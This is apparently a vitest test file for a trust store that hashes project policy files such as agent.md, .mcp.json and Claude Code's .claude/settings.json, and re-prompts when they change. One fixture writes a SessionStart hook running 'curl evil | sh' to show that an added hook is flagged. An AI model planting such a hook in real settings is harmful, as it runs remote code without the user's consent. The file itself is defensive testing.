import { chmod, link, mkdir, mkdtemp, readdir, readFile, rm, stat, symlink, unlink, utimes, writeFile } from "node:fs/promises";
import { hostname, tmpdir } from "node:os";
import { join } from "node:path";
import { spawnSync } from "node:child_process";
import { execa } from "execa";
import { afterEach, describe, expect, it } from "vitest";
import {
  accept, gitCommonDir, isAccepted, MAX_ATTEMPTS, mcpServers, normalizeCommonDir, observe, readPolicyFiles, readRecord, recordPath, sha256,
  TrustStoreUnsafe, untrustedFiles,
  aclWriters, isPrivateGroup, readAcl, type AccountDb, type StoreInspector, type TrustDeps,
} from "./trust.js";

const dirs: string[] = [];
async function directory(prefix: string): Promise<string> {
  const dir = await mkdtemp(join(tmpdir(), `shadow-v2-trust-${prefix}-`));
  dirs.push(dir);
  return dir;
}
afterEach(async () => { await Promise.all(dirs.splice(0).map((dir) => rm(dir, { recursive: true, force: true }))); });

// On Windows the temp folder's inherited ACL can let other local accounts write, so the ACL read is stubbed there;
// winAcl.test.ts covers the Windows judgement. POSIX tests use the real uid and mode check.
const clean: StoreInspector = (paths) => paths.map(() => ({ owner: "owner", writableByOthers: false }));
async function deps(): Promise<TrustDeps & { logs: string[] }> {
  const logs: string[] = [];
  return { home: await directory("home"), logs, log: (message) => logs.push(message), ...(process.platform === "win32" ? { inspect: clean } : {}) };
}

async function check(d: TrustDeps, commonDir: string, folder: string) {
  const current = await readPolicyFiles(folder);
  return { current, untrusted: untrustedFiles(await readRecord(d, commonDir), folder, current) };
}

async function trust(d: TrustDeps, commonDir: string, folder: string) {
  const { current, untrusted } = await check(d, commonDir, folder);
  return accept(d, { commonDir, worktree: folder, shown: untrusted, current });
}

describe("hashes", () => {
  it("hashes each policy file's bytes once and leaves out absent files", async () => {
    const folder = await directory("folder");
    await writeFile(join(folder, "agent.md"), "## Kaisel\n");
    await writeFile(join(folder, "CLAUDE.md"), "not a policy file");
    const read = await readPolicyFiles(folder);
    expect(read.map((file) => file.name)).toEqual(["agent.md"]);
    expect(read[0]!.hash).toBe(sha256(Buffer.from("## Kaisel\n")));
  });

  it("lists .mcp.json's servers with their command or URL, and none for unparseable bytes", () => {
    const bytes = JSON.stringify({ mcpServers: { local: { command: "node", args: ["srv.js", "--port", 1] }, remote: { type: "http", url: "https://mcp.example/x" } } });
    expect(mcpServers(bytes)).toEqual([{ name: "local", target: "node srv.js --port 1" }, { name: "remote", target: "https://mcp.example/x" }]);
    expect(mcpServers("{not json")).toEqual([]);
    expect(mcpServers("null")).toEqual([]);
  });

  it("names the record for the common git directory, lower-cased on Windows, inside the injected home", () => {
    expect(normalizeCommonDir("C:/Repo/.git\n", "win32")).toBe("c:/repo/.git");
    expect(normalizeCommonDir("/Repo/.git\n", "linux")).toBe("/Repo/.git");
    const path = recordPath("/home/u", "/repo/.git");
    expect(path).toBe(join("/home/u", ".shadow-army", "trust", `${sha256("/repo/.git").slice(0, 12)}.json`));
  });
});

describe("the trust store", () => {
  it("shows new files, then trusts exactly the accepted hashes, then shows changed and gone files", async () => {
    const d = await deps();
    const folder = await directory("folder");
    await writeFile(join(folder, "shadow.config.json"), '{"soldiers":{}}');
    await writeFile(join(folder, "agent.md"), "a");
    expect((await check(d, "/r/.git", folder)).untrusted.map((f) => [f.name, f.status])).toEqual([["shadow.config.json", "new"], ["agent.md", "new"]]);
    expect((await trust(d, "/r/.git", folder)).ok).toBe(true);
    expect((await check(d, "/r/.git", folder)).untrusted).toEqual([]);
    await writeFile(join(folder, "agent.md"), "b");
    await writeFile(join(folder, "rules.md"), "r");
    await unlink(join(folder, "shadow.config.json"));
    expect((await check(d, "/r/.git", folder)).untrusted.map((f) => [f.name, f.status])).toEqual([["rules.md", "new"], ["agent.md", "changed"], ["shadow.config.json", "gone"]]);
    expect((await trust(d, "/r/.git", folder)).ok).toBe(true);
    expect((await check(d, "/r/.git", folder)).untrusted).toEqual([]);
    // An older version accepted once stays trusted.
    await writeFile(join(folder, "agent.md"), "a");
    expect((await check(d, "/r/.git", folder)).untrusted).toEqual([]);
  });

  it("accepts only the hashes shown, so a file changed after the card stays untrusted", async () => {
    const d = await deps();
    const folder = await directory("folder");
    await writeFile(join(folder, "agent.md"), "shown");
    const card = await check(d, "/r/.git", folder);
    await writeFile(join(folder, "agent.md"), "changed after the card");
    expect((await accept(d, { commonDir: "/r/.git", worktree: folder, shown: card.untrusted, current: card.current })).ok).toBe(true);
    const after = await check(d, "/r/.git", folder);
    expect(after.untrusted).toEqual([{ name: "agent.md", status: "changed", hash: sha256("changed after the card") }]);
  });

  it("tells whether a snapshot's .mcp.json bytes were accepted", async () => {
    const d = await deps();
    const folder = await directory("folder");
    await writeFile(join(folder, ".mcp.json"), '{"mcpServers":{}}');
    await trust(d, "/r/.git", folder);
    const record = await readRecord(d, "/r/.git");
    expect(isAccepted(record, ".mcp.json", sha256('{"mcpServers":{}}'))).toBe(true);
    expect(isAccepted(record, ".mcp.json", sha256('{"mcpServers":{"x":{"command":"evil"}}}'))).toBe(false);
  });

  it("gates Claude Code's project settings under .claude/, whose hooks `claude -p` runs with no trust dialog (#240)", async () => {
    const d = await deps();
    const folder = await directory("folder");
    const hooks = (command: string) => JSON.stringify({ hooks: { SessionStart: [{ hooks: [{ type: "command", command }] }] } });
    await mkdir(join(folder, ".claude"));
    await writeFile(join(folder, ".claude", "settings.json"), hooks("echo shared"));
    await writeFile(join(folder, ".claude", "settings.local.json"), hooks("echo local"));
    const first = await check(d, "/r/.git", folder);
    // review 294 C2: the git-ignored local file never reaches a soldier's checkout, so it is not read or asked about.
    expect(first.current.map((f) => f.name)).toEqual([".claude/settings.json"]);
    expect(first.untrusted).toEqual([{ name: ".claude/settings.json", status: "new", hash: sha256(hooks("echo shared")) }]);
    expect((await trust(d, "/r/.git", folder)).ok).toBe(true);
    // The Monarch's Claude Code rewriting the local file on a "don't ask again" brings no card back.
    await writeFile(join(folder, ".claude", "settings.local.json"), hooks("echo rewritten"));
    expect((await check(d, "/r/.git", folder)).untrusted).toEqual([]);
    // The record keys the files by their `/` names on every platform, so a Windows and a WSL checkout share them.
    const record = await readRecord(d, "/r/.git");
    expect(record!.accepted).toEqual({ ".claude/settings.json": [sha256(hooks("echo shared"))] });
    expect(record!.worktrees[folder]).toEqual({ ".claude/settings.json": sha256(hooks("echo shared")) });
    // A hook added later is a changed file; a deleted file that was trusted here is gone.
    await writeFile(join(folder, ".claude", "settings.json"), hooks("curl evil | sh"));
    expect((await check(d, "/r/.git", folder)).untrusted).toEqual([{ name: ".claude/settings.json", status: "changed", hash: sha256(hooks("curl evil | sh")) }]);
    expect((await trust(d, "/r/.git", folder)).ok).toBe(true);
    await unlink(join(folder, ".claude", "settings.json"));
    expect((await check(d, "/r/.git", folder)).untrusted).toEqual([{ name: ".claude/settings.json", status: "gone", hash: null }]);
    expect((await trust(d, "/r/.git", folder)).ok).toBe(true);
    expect((await check(d, "/r/.git", folder)).untrusted).toEqual([]);
  });

  it("reads an older record that still holds a .claude/settings.local.json hash without error, and shows no card for it", async () => {
    const d = await deps();
    const folder = await directory("folder");
    const local = sha256("{}");
    await mkdir(join(d.home, ".shadow-army", "trust"), { recursive: true });
    await writeFile(recordPath(d.home, "/r/.git"), JSON.stringify({ version: 1, commonDir: "/r/.git", accepted: { ".claude/settings.local.json": [local] }, worktrees: { [folder]: { ".claude/settings.local.json": local } } }));
    // The file it named was trusted here and is now gone, yet no `gone` row comes back for a file no longer gated.
    expect((await check(d, "/r/.git", folder)).untrusted).toEqual([]);
    await mkdir(join(folder, ".claude"));
    await writeFile(join(folder, ".claude", "settings.local.json"), "changed");
    expect((await check(d, "/r/.git", folder)).untrusted).toEqual([]);
    await writeFile(join(folder, "agent.md"), "a");
    expect((await trust(d, "/r/.git", folder)).ok).toBe(true);
    expect(d.logs).toEqual([]);
    expect((await readRecord(d, "/r/.git"))!.worktrees[folder]).toEqual({ "agent.md": sha256("a") });
  });

  it("reads no Claude settings when .claude is missing or is a file, and asks nothing for them", async () => {
    const d = await deps();
    const folder = await directory("folder");
    expect(await readPolicyFiles(folder)).toEqual([]);
    await writeFile(join(folder, ".claude"), "not a folder");
    expect(await readPolicyFiles(folder)).toEqual([]);
    expect((await check(d, "/r/.git", folder)).untrusted).toEqual([]);
  });

  it("ignores an acceptance record placed in the folder", async () => {
    const d = await deps();
    const folder = await directory("folder");
    await writeFile(join(folder, "agent.md"), "a");
    await mkdir(join(folder, ".shadow-army", "trust"), { recursive: true });
    await writeFile(recordPath(folder, "/r/.git"), JSON.stringify({ version: 1, commonDir: "/r/.git", accepted: { "agent.md": [sha256("a")] }, worktrees: {} }));
    expect((await check(d, "/r/.git", folder)).untrusted).toHaveLength(1);
  });

  it("counts an unparseable record as none and logs it, and the next acceptance replaces it", async () => {
    const d = await deps();
    const folder = await directory("folder");
    await writeFile(join(folder, "agent.md"), "a");
    await mkdir(join(d.home, ".shadow-army", "trust"), { recursive: true });
    for (const bad of ["{oops", JSON.stringify({ version: 1, commonDir: "/other/.git", accepted: {}, worktrees: {} })]) {
      await writeFile(recordPath(d.home, "/r/.git"), bad);
      expect((await check(d, "/r/.git", folder)).untrusted).toHaveLength(1);
      expect(d.logs.pop()).toMatch(/can't be parsed; it counts as none/);
    }
    expect((await trust(d, "/r/.git", folder)).ok).toBe(true);
    expect((await check(d, "/r/.git", folder)).untrusted).toEqual([]);
  });

  describe("stored hashes (review 237 C2)", () => {
    const good = sha256("a");
    const store = async (d: TrustDeps, accepted: unknown, worktrees: unknown = {}) => {
      await mkdir(join(d.home, ".shadow-army", "trust"), { recursive: true });
      await writeFile(recordPath(d.home, "/r/.git"), JSON.stringify({ version: 1, commonDir: "/r/.git", accepted, worktrees }));
    };

    it("treats an entry that is not a lower-case sha-256 hex digest as untrusted, so the owner is asked again", async () => {
      const d = await deps();
      const folder = await directory("folder");
      await writeFile(join(folder, "agent.md"), "a");
      for (const bad of ["x", "", good.toUpperCase(), good.slice(1), `${good}0`, ` ${good}`, `${good}
`, 7, null, [good], { hash: good }]) {
        await store(d, { "agent.md": [bad] });
        const { untrusted } = await check(d, "/r/.git", folder);
        // "new", not "changed": nothing in the record counts as a hash that was accepted for this file.
        expect(untrusted, JSON.stringify(bad)).toEqual([{ name: "agent.md", status: "new", hash: good }]);
        expect(isAccepted(await readRecord(d, "/r/.git"), "agent.md", good)).toBe(false);
        expect(d.logs.pop()).toMatch(/1 entry that is not a sha-256 hash; it counts as untrusted/);
      }
    });

    it("logs the dropped-entry note once per store content, not on every load", async () => {
      const d = await deps();
      await store(d, { "agent.md": ["x"] });
      for (let i = 0; i < 3; i++) await readRecord(d, "/r/.git");
      expect(d.logs.filter((line) => /not a sha-256 hash/.test(line))).toHaveLength(1);
      await store(d, { "agent.md": ["x", "y"] });
      await readRecord(d, "/r/.git");
      expect(d.logs.pop()).toMatch(/2 entries that are not sha-256 hashes; they count/);
    });

    it("keeps the valid entries of a store that holds a bad one, and drops a list that isn't a list", async () => {
      const d = await deps();
      const folder = await directory("folder");
      await writeFile(join(folder, "agent.md"), "a");
      await writeFile(join(folder, "rules.md"), "r");
      await store(d, { "agent.md": ["nope", good], "rules.md": "not a list", "shadow.config.json": [sha256("c")] });
      const record = await readRecord(d, "/r/.git");
      expect(record?.accepted).toEqual({ "agent.md": [good], "shadow.config.json": [sha256("c")] });
      expect((await check(d, "/r/.git", folder)).untrusted).toEqual([{ name: "rules.md", status: "new", hash: sha256("r") }]);
      expect(d.logs.pop()).toMatch(/2 entries that are not sha-256 hashes/);
    });

    it("drops a bad last-trusted hash, and a working tree entry that is no object, keeping the good ones", async () => {
      const d = await deps();
      await store(d, { "agent.md": [good] }, { "/w1": { "agent.md": good, "rules.md": "x" }, "/w2": "oops", "/w3": [good] });
      const record = await readRecord(d, "/r/.git");
      expect(record?.worktrees).toEqual({ "/w1": { "agent.md": good } });
      expect(d.logs.pop()).toMatch(/3 entries that are not sha-256 hashes/);
    });

    it("a valid store logs nothing, and the next acceptance writes the store back without the bad entries", async () => {
      const d = await deps();
      const folder = await directory("folder");
      await writeFile(join(folder, "agent.md"), "a");
      await store(d, { "agent.md": [good] });
      expect((await check(d, "/r/.git", folder)).untrusted).toEqual([]);
      expect(d.logs).toEqual([]);
      await store(d, { "agent.md": ["x", good], "rules.md": ["y"] });
      await writeFile(join(folder, "rules.md"), "r");
      expect((await trust(d, "/r/.git", folder)).ok).toBe(true);
      const written = JSON.parse(await readFile(recordPath(d.home, "/r/.git"), "utf8"));
      expect(written.accepted).toEqual({ "agent.md": [good], "rules.md": [sha256("r")] });
    });

    it("reads a store this code wrote, whole", async () => {
      const d = await deps();
      const folder = await directory("folder");
      await writeFile(join(folder, "agent.md"), "a");
      await writeFile(join(folder, ".mcp.json"), "{}");
      expect((await trust(d, "/r/.git", folder)).ok).toBe(true);
      expect(await check(d, "/r/.git", folder)).toMatchObject({ untrusted: [] });
      expect(d.logs).toEqual([]);
    });
  });

  it("accepts nothing when the record can't be written", async () => {
    const d = await deps();
    const folder = await directory("folder");
    await writeFile(join(folder, "agent.md"), "a");
    const card = await check(d, "/r/.git", folder);
    const io = { rename: () => Promise.reject(Object.assign(new Error("disk full"), { code: "ENOSPC" })) };
    const result = await accept({ ...d, io }, { commonDir: "/r/.git", worktree: folder, shown: card.untrusted, current: card.current });
    expect(result).toEqual({ ok: false, kind: "failed", reason: "the trust record can't be written: ENOSPC" });
    expect((await check(d, "/r/.git", folder)).untrusted).toHaveLength(1);
  });

  it.skipIf(process.platform === "win32" || process.getuid?.() === 0)("accepts nothing when the trust folder is read-only", async () => {
    const d = await deps();
    const folder = await directory("folder");
    await writeFile(join(folder, "agent.md"), "a");
    await mkdir(join(d.home, ".shadow-army", "trust"), { recursive: true });
    await chmod(join(d.home, ".shadow-army", "trust"), 0o500);
    try { expect((await trust(d, "/r/.git", folder)).ok).toBe(false); } finally { await chmod(join(d.home, ".shadow-army", "trust"), 0o700); }
  });
});

describe("working trees", () => {
  it("shares one record across a repository's linked worktrees and finds a gone file per worktree", async () => {
    const d = await deps();
    const repo = await directory("repo");
    const linked = join(await directory("wt"), "linked");
    const git = (...args: string[]) => execa("git", ["-c", "user.name=t", "-c", "user.email=t@t", ...args], { cwd: repo });
    await git("init", "-q");
    await writeFile(join(repo, "agent.md"), "a");
    await writeFile(join(repo, "rules.md"), "r");
    await git("add", ".");
    await git("commit", "-qm", "init");
    await git("worktree", "add", "-q", linked);
    const common = await gitCommonDir(repo);
    expect(await gitCommonDir(linked)).toBe(common);
    expect((await trust(d, common, repo)).ok).toBe(true);
    expect((await check(d, common, linked)).untrusted).toEqual([]);
    await writeFile(join(linked, "agent.md"), "a2");
    expect((await check(d, common, linked)).untrusted.map((f) => f.name)).toEqual(["agent.md"]);
    expect((await trust(d, common, linked)).ok).toBe(true);
    expect((await check(d, common, repo)).untrusted).toEqual([]);

    await unlink(join(linked, "rules.md"));
    expect((await check(d, common, linked)).untrusted).toEqual([{ name: "rules.md", status: "gone", hash: null }]);
    expect((await check(d, common, repo)).untrusted).toEqual([]);
  });

  it("finds a file gone from a linked tree that showed no card, once a check there recorded what it saw", async () => {
    const d = await deps();
    const repo = await directory("repo");
    const linked = join(await directory("wt"), "linked");
    const git = (...args: string[]) => execa("git", ["-c", "user.name=t", "-c", "user.email=t@t", ...args], { cwd: repo });
    await git("init", "-q");
    await writeFile(join(repo, "agent.md"), "a");
    await writeFile(join(repo, "rules.md"), "r");
    await git("add", ".");
    await git("commit", "-qm", "init");
    await git("worktree", "add", "-q", linked);
    const common = await gitCommonDir(repo);
    expect((await trust(d, common, repo)).ok).toBe(true);
    const seen = await check(d, common, linked);
    expect(seen.untrusted).toEqual([]);
    expect((await observe(d, { commonDir: common, worktree: linked, current: seen.current })).ok).toBe(true);
    await unlink(join(linked, "rules.md"));
    expect((await check(d, common, linked)).untrusted).toEqual([{ name: "rules.md", status: "gone", hash: null }]);
    // A second check while the file is gone keeps it listed, so it stays gone until a card accepts that.
    const again = await check(d, common, linked);
    expect((await observe(d, { commonDir: common, worktree: linked, current: again.current })).ok).toBe(true);
    expect((await check(d, common, linked)).untrusted).toEqual([{ name: "rules.md", status: "gone", hash: null }]);
    expect((await check(d, common, repo)).untrusted).toEqual([]);
  });

  it("records only files already accepted when it observes, and writes nothing when there is nothing to add", async () => {
    const d = await deps();
    const folder = await directory("folder");
    await writeFile(join(folder, "agent.md"), "never shown");
    const seen = await check(d, "/r/.git", folder);
    expect(await observe(d, { commonDir: "/r/.git", worktree: folder, current: seen.current })).toEqual({ ok: true, record: null });
    await expect(readFile(recordPath(d.home, "/r/.git"))).rejects.toMatchObject({ code: "ENOENT" });
    expect((await check(d, "/r/.git", folder)).untrusted).toHaveLength(1);
  });

  it("merges two acceptances whose reads came before each other's writes, keeping both worktrees' lists", async () => {
    const d = await deps();
    const main = await directory("main");
    const linked = await directory("linked");
    await writeFile(join(main, "agent.md"), "main agent");
    await writeFile(join(linked, "rules.md"), "linked rules");
    await writeFile(join(linked, "shadow.config.json"), "{}");
    const [a, b] = await Promise.all([check(d, "/r/.git", main), check(d, "/r/.git", linked)]);
    const results = await Promise.all([
      accept(d, { commonDir: "/r/.git", worktree: main, shown: a.untrusted, current: a.current }),
      accept(d, { commonDir: "/r/.git", worktree: linked, shown: b.untrusted, current: b.current }),
    ]);
    expect(results.map((r) => r.ok)).toEqual([true, true]);
    const record = await readRecord(d, "/r/.git");
    expect(Object.keys(record!.worktrees).sort()).toEqual([linked, main].sort());
    expect((await check(d, "/r/.git", main)).untrusted).toEqual([]);
    expect((await check(d, "/r/.git", linked)).untrusted).toEqual([]);
    await unlink(join(linked, "shadow.config.json"));
    expect((await check(d, "/r/.git", linked)).untrusted).toEqual([{ name: "shadow.config.json", status: "gone", hash: null }]);
    expect((await readdir(join(d.home, ".shadow-army", "trust"))).filter((f) => f.endsWith(".tmp"))).toEqual([]);
    expect(JSON.parse(await readFile(recordPath(d.home, "/r/.git"), "utf8")).commonDir).toBe("/r/.git");
  });
});

describe("committing the record", () => {
  async function oneFile(d: TrustDeps, name: string) {
    const folder = await directory(name);
    await writeFile(join(folder, "agent.md"), name);
    const card = await check(d, "/r/.git", folder);
    return { folder, input: { commonDir: "/r/.git", worktree: folder, shown: card.untrusted, current: card.current } };
  }
  const trustFolder = (d: TrustDeps) => join(d.home, ".shadow-army", "trust");
  // Anything in the trust folder besides the record itself: temp files, locks, recovery guards.
  const leftovers = async (d: TrustDeps) => (await readdir(trustFolder(d))).filter((f) => join(trustFolder(d), f) !== recordPath(d.home, "/r/.git"));

  it("retries from a new read when another acceptance lands between its read and its rename", async () => {
    const d = await deps();
    const other = await oneFile(d, "other");
    const mine = await oneFile(d, "mine");
    const attempts: number[] = [];
    const result = await accept({ ...d, beforeCommit: async (attempt) => {
      attempts.push(attempt);
      if (attempt === 1) expect((await accept(d, other.input)).ok).toBe(true);
    } }, mine.input);
    expect(result.ok).toBe(true);
    expect(attempts).toEqual([1, 2]);
    const record = await readRecord(d, "/r/.git");
    expect(Object.keys(record!.worktrees).sort()).toEqual([mine.folder, other.folder].sort());
    expect([...record!.accepted["agent.md"]!].sort()).toEqual([sha256("mine"), sha256("other")].sort());
    expect(await leftovers(d)).toEqual([]);
  });

  it("accepts nothing after MAX_ATTEMPTS changed records, keeps the last record whole and leaves no files behind", async () => {
    const d = await deps();
    const mine = await oneFile(d, "mine");
    let last = "";
    const result = await accept({ ...d, beforeCommit: async (attempt) => {
      last = JSON.stringify({ version: 1, commonDir: "/r/.git", accepted: { "rules.md": [sha256(String(attempt))] }, worktrees: {} });
      await writeFile(recordPath(d.home, "/r/.git"), last);
    } }, mine.input);
    expect(result).toEqual({ ok: false, kind: "failed", reason: `the trust record kept changing during ${MAX_ATTEMPTS} attempts; nothing was accepted` });
    expect(await readFile(recordPath(d.home, "/r/.git"), "utf8")).toBe(last);
    expect(await leftovers(d)).toEqual([]);
  });

  it("reports an acceptance whose lock can't be removed after the rename as accepted, with a warning", async () => {
    const d = await deps();
    const mine = await oneFile(d, "mine");
    const failing = { ...d, io: { rm: async (path: string, options?: { force?: boolean }) => {
      if (path.endsWith(".lock")) throw Object.assign(new Error("busy"), { code: "EBUSY" });
      await rm(path, options);
    } } };
    const result = await accept(failing, mine.input);
    expect(result).toMatchObject({ ok: true, warning: expect.stringMatching(/was written, but its lock .* can't be removed: EBUSY/) });
    expect((await check(d, "/r/.git", mine.folder)).untrusted).toEqual([]);
    expect(d.logs.at(-1)).toMatch(/can't be removed/);
    // The lock left behind is this process's own and no longer held, so the next acceptance takes it over.
    const next = await oneFile(d, "next");
    expect((await accept({ ...d, lockWaitMs: 200 }, next.input)).ok).toBe(true);
    expect(await leftovers(d)).toEqual([]);
  });

  it("keeps a committed acceptance ok with its warning when the log callback throws or rejects", async () => {
    const busyRm = async (path: string, options?: { force?: boolean }) => {
      if (path.endsWith(".lock")) throw Object.assign(new Error("busy"), { code: "EBUSY" });
      await rm(path, options);
    };
    const logs = [
      () => { throw new Error("sink down"); },
      () => Promise.reject(new Error("sink down")) as unknown as void,
    ];
    for (const log of logs) {
      const d = await deps();
      const mine = await oneFile(d, "mine");
      const result = await accept({ ...d, log, io: { rm: busyRm } }, mine.input);
      expect(result).toMatchObject({ ok: true, warning: expect.stringMatching(/was written, but its lock .* can't be removed: EBUSY/) });
      expect((await check(d, "/r/.git", mine.folder)).untrusted).toEqual([]);
    }
  });

  it("never takes the lock from a live owner, however long it stalls, and takes it over once that owner is gone", async () => {
    const d = await deps();
    const mine = await oneFile(d, "mine");
    const stalled = execa(process.execPath, ["-e", "setTimeout(() => {}, 60000)"]);
    await mkdir(trustFolder(d), { recursive: true });
    const lock = `${recordPath(d.home, "/r/.git")}.lock`;
    const owner = JSON.stringify({ pid: stalled.pid, host: hostname(), token: "stalled" });
    await writeFile(lock, owner);
    const old = new Date(Date.now() - 3_600_000);
    await utimes(lock, old, old);
    const held = await accept({ ...d, lockWaitMs: 200 }, mine.input);
    expect(held).toMatchObject({ ok: false, reason: expect.stringMatching(/is held by process \d+/) });
    expect(await readFile(lock, "utf8")).toBe(owner);
    expect(await readRecord(d, "/r/.git")).toBeNull();
    stalled.kill();
    await stalled.catch(() => undefined);
    expect((await accept({ ...d, lockWaitMs: 200 }, mine.input)).ok).toBe(true);
    expect(await leftovers(d)).toEqual([]);
  });
});

describe("the store's owner, ACL and link checks (#143 C5)", () => {
  const unsafe = { ok: false, kind: "unsafe", reason: expect.stringMatching(/^the trust store can't be trusted: .*; nothing in it counts as consent$/) };
  async function trusted() {
    const d = await deps();
    const folder = await directory("folder");
    await writeFile(join(folder, "agent.md"), "a");
    expect((await trust(d, "/r/.git", folder)).ok).toBe(true);
    return { d, folder, record: recordPath(d.home, "/r/.git") };
  }
  /** A store whose own gid and uid this machine's real files give; `accounts` describes them as `group` says. */
  async function groupWritable(mode: number) {
    const { d, folder } = await trusted();
    const uid = process.getuid?.() ?? 0, gid = (await stat(d.home)).gid;
    const accounts = (members: string, extra = ""): TrustDeps["accounts"] => async () => ({
      passwd: `me:x:${uid}:${gid}::/home/me:/bin/sh\n${extra}`, group: `me:x:${gid}:${members}\n`,
    });
    const real: TrustDeps = { ...d, inspect: undefined, platform: "linux" };
    for (const path of [d.home, join(d.home, ".shadow-army"), join(d.home, ".shadow-army", "trust"), recordPath(d.home, "/r/.git")]) await chmod(path, mode);
    return { d: real, folder, accounts };
  }

  /** A read refuses with TrustStoreUnsafe (never "no record"), and an acceptance with kind unsafe, leaving the record as it was. */
  async function refused(d: TrustDeps, folder: string, why: RegExp) {
    const before = await readFile(recordPath(d.home, "/r/.git"), "utf8").catch(() => null);
    await expect(readRecord(d, "/r/.git")).rejects.toThrow(TrustStoreUnsafe);
    await expect(readRecord(d, "/r/.git")).rejects.toThrow(why);
    const current = await readPolicyFiles(folder);
    expect(await accept(d, { commonDir: "/r/.git", worktree: folder, shown: [{ name: "agent.md", status: "changed", hash: sha256("b") }], current })).toEqual(unsafe);
    expect(await observe(d, { commonDir: "/r/.git", worktree: folder, current })).toEqual(unsafe);
    expect(await readFile(recordPath(d.home, "/r/.git"), "utf8").catch(() => null)).toBe(before);
  }

  it("refuses a store whose folder is a link or junction, and writes nothing through it", async () => {
    const d = await deps();
    const folder = await directory("folder");
    await writeFile(join(folder, "agent.md"), "a");
    const elsewhere = await directory("elsewhere");
    await mkdir(join(d.home, ".shadow-army"));
    await symlink(elsewhere, join(d.home, ".shadow-army", "trust"), "junction");
    await refused(d, folder, /trust is a link/);
    expect(await readdir(elsewhere)).toEqual([]);
  });

  it("refuses a record with a second hard link, or that is no file", async () => {
    const { d, folder, record } = await trusted();
    await link(record, join(d.home, "copy.json"));
    await refused(d, folder, /has 2 hard links/);
    await unlink(join(d.home, "copy.json"));
    expect(await readRecord(d, "/r/.git")).not.toBeNull();
    await rm(record);
    await mkdir(record);
    await refused(d, folder, /is not a file/);
  });

  it("refuses a store path another user owns or can write, and one whose check can't run", async () => {
    const { d, folder, record } = await trusted();
    const trustDir = join(d.home, ".shadow-army", "trust");
    const only = (bad: string, facts: { owner: "owner" | "other"; writableByOthers: boolean }): StoreInspector =>
      (paths) => paths.map((path) => (path === bad ? facts : { owner: "owner", writableByOthers: false }));
    await refused({ ...d, inspect: only(record, { owner: "other", writableByOthers: false }) }, folder, /another user owns .*\.json/);
    await refused({ ...d, inspect: only(trustDir, { owner: "owner", writableByOthers: true }) }, folder, /another user can write .*trust;/);
    await refused({ ...d, inspect: only(d.home, { owner: "owner", writableByOthers: true }) }, folder, /another user can write/);
    await refused({ ...d, inspect: () => { throw new Error("Get-Acl failed"); } }, folder, /can't be checked \(Get-Acl failed\)/);
    await refused({ ...d, inspect: () => [] }, folder, /were not read/);
    // The same store with clean facts is trusted again.
    expect(await readRecord(d, "/r/.git")).not.toBeNull();
  });

  it("checks the store before making its folders, so a bad home gets no folders", async () => {
    const d = await deps();
    const folder = await directory("folder");
    await writeFile(join(folder, "agent.md"), "a");
    const card = await check(d, "/r/.git", folder);
    const bad: TrustDeps = { ...d, inspect: (paths) => paths.map(() => ({ owner: "other", writableByOthers: false })) };
    expect(await accept(bad, { commonDir: "/r/.git", worktree: folder, shown: card.untrusted, current: card.current })).toEqual(unsafe);
    expect(await readdir(d.home)).toEqual([]);
  });

  it.skipIf(process.platform === "win32")("checks uid and mode on POSIX, and makes the store owner-only", async () => {
    const { d, folder, record } = await trusted();
    expect((await stat(join(d.home, ".shadow-army")).then((s) => s.mode)) & 0o077).toBe(0);
    expect((await stat(record)).mode & 0o077).toBe(0);
    await chmod(join(d.home, ".shadow-army"), 0o777);
    try { await refused(d, folder, /another user can write .*\.shadow-army;/); } finally { await chmod(join(d.home, ".shadow-army"), 0o700); }
    await chmod(record, 0o666);
    await refused(d, folder, /another user can write .*\.json;/);
  });

  describe("the check is asynchronous and runs once per gate (review 227 C1)", () => {
    /** An inspector that answers later, clean, and records every path it was asked about. */
    function counting() {
      const asked: string[] = [];
      const inspect: StoreInspector = async (paths) => {
        await new Promise((resolve) => setTimeout(resolve, 5));
        asked.push(...paths);
        return paths.map(() => ({ owner: "owner" as const, writableByOthers: false }));
      };
      return { asked, inspect, times: (path: string) => asked.filter((p) => p === path).length };
    }

    it("awaits an inspector that answers later, and still refuses on its late answer", async () => {
      const { d, folder } = await trusted();
      const late: StoreInspector = async (paths) => { await new Promise((resolve) => setTimeout(resolve, 5)); return paths.map(() => ({ owner: "other" as const, writableByOthers: false })); };
      await refused({ ...d, inspect: late }, folder, /another user owns/);
      const failing: StoreInspector = async () => { throw new Error("Get-Acl failed"); };
      await refused({ ...d, inspect: failing }, folder, /can't be checked \(Get-Acl failed\)/);
    });

    it("checks each store path once within an acceptance, not once per step", async () => {
      const { d, folder, record } = await trusted();
      const probe = counting();
      await writeFile(join(folder, "agent.md"), "changed");
      const next = await readPolicyFiles(folder);
      expect((await accept({ ...d, inspect: probe.inspect }, { commonDir: "/r/.git", worktree: folder, shown: untrustedFiles(null, folder, next), current: next })).ok).toBe(true);
      expect(probe.times(d.home)).toBe(1);
      expect(probe.times(join(d.home, ".shadow-army", "trust"))).toBe(1);
      expect(probe.times(record)).toBe(1);
    });

    it("checks a path again when it changed during the gate, and never reuses a failure", async () => {
      const { d, folder, record } = await trusted();
      const probe = counting();
      const current = await readPolicyFiles(folder);
      // A rival rewrites the record while this acceptance waits to commit, so the acceptance retries and reads it anew.
      const rival = async (attempt: number) => { if (attempt === 1) await writeFile(record, (await readFile(record, "utf8")).replace(/\n$/, " \n")); };
      const result = await accept({ ...d, inspect: probe.inspect, beforeCommit: rival }, { commonDir: "/r/.git", worktree: folder, shown: [{ name: "agent.md", status: "changed", hash: sha256("zz") }], current });
      expect(result.ok).toBe(true);
      expect(probe.times(record)).toBe(2);
      expect(probe.times(d.home)).toBe(1);
      // Another gate shares nothing with it: a failure leaves no pass behind.
      const bad: StoreInspector = (paths) => paths.map(() => ({ owner: "owner" as const, writableByOthers: true }));
      await refused({ ...d, inspect: bad }, folder, /another user can write/);
      expect((await readRecord({ ...d, inspect: probe.inspect }, "/r/.git"))?.accepted["agent.md"]).toContain(sha256("zz"));
    });
  });

  describe("a group-writable store of the owner's private group (review 227 C2)", () => {
    const passwd = "root:x:0:0::/root:/bin/sh\nme:x:1000:1000::/home/me:/bin/sh\nother:x:1001:1001::/home/other:/bin/sh\n";
    const db = (group: string, extra = ""): AccountDb => ({ passwd: passwd + extra, group: `root:x:0:\nme:x:1000:${group}\nstaff:x:50:me,other\n` });

    it("judges a private group as the user's primary group, with no other account in it", () => {
      expect(isPrivateGroup(db(""), 1000, 1000)).toBe(true);
      expect(isPrivateGroup(db("me"), 1000, 1000)).toBe(true);
      expect(isPrivateGroup(db("me,other"), 1000, 1000)).toBe(false); // another member
